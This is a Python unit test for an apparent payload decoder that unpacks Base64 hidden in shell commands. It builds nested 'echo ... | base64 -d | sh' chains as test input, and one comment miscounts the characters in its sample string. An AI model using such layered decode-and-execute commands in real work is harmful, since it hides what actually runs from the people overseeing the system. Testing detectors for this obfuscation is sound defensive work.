    def test_chinese_utf8_and_three_layer_nested_base64(self) -> None:
        import base64

        from motlhala import payloads

        # Short Chinese text (no ASCII spaces, only 3 chars = 9 UTF-8 bytes)
        zh_short = "中文报告！"
        zh_short_b64 = base64.b64encode(zh_short.encode("utf-8")).decode("ascii")
        res_s = payloads.decode_text_recursively(f"echo {zh_short_b64} | base64 -d")
        self.assertTrue(res_s.payloads, res_s)
        self.assertIn(zh_short, res_s.decoded_text)

        # 3-layer nested Base64 wrapping multi-line Chinese Markdown
        l3_md = "# 测试报告\n内容一\n内容二\n"
        l3_b64 = base64.b64encode(l3_md.encode("utf-8")).decode("ascii")
        l2_cmd = f"printf '%s' '{l3_b64}' | base64 -d > /test.md"
        l2_b64 = base64.b64encode(l2_cmd.encode("utf-8")).decode("ascii")
        l1_cmd = f"echo '{l2_b64}' | base64 -d | sh"
        l1_b64 = base64.b64encode(l1_cmd.encode("utf-8")).decode("ascii")
        outer = f"echo '{l1_b64}' | base64 -d | sh"

        txt, plist = payloads.extract_searchable_payload_text(outer, max_depth=5)
        self.assertTrue(plist)
        self.assertGreaterEqual(max(p.depth for p in plist), 3)
        self.assertIn("测试报告", txt)
        self.assertIn("/test.md", txt)


if __name__ == "__main__":
    unittest.main()
